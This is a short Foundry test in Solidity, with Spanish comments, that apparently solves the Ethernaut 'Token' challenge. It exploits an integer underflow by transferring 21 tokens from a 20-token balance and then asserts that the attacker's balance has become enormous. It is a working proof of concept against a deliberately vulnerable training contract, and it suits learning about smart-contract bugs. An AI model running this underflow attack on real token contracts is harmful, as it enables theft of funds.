// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/levels/Token.sol";

contract TokenTest is Test {
    Token level;
    address attacker = makeAddr("attacker");

    function setUp() public {
        level = new Token(21_000_000); // suministro inicial para el "banco"
        level.transfer(attacker, 20); // como en Ethernaut: empiezas con 20
    }

    function test_Exploit() public {
        assertEq(level.balanceOf(attacker), 20);

        // Transferir más de lo que tienes -> underflow -> saldo gigantesco
        vm.prank(attacker);
        level.transfer(address(0xdead), 21);

        assertGt(level.balanceOf(attacker), 1e18, "no se desbordo");
    }
}
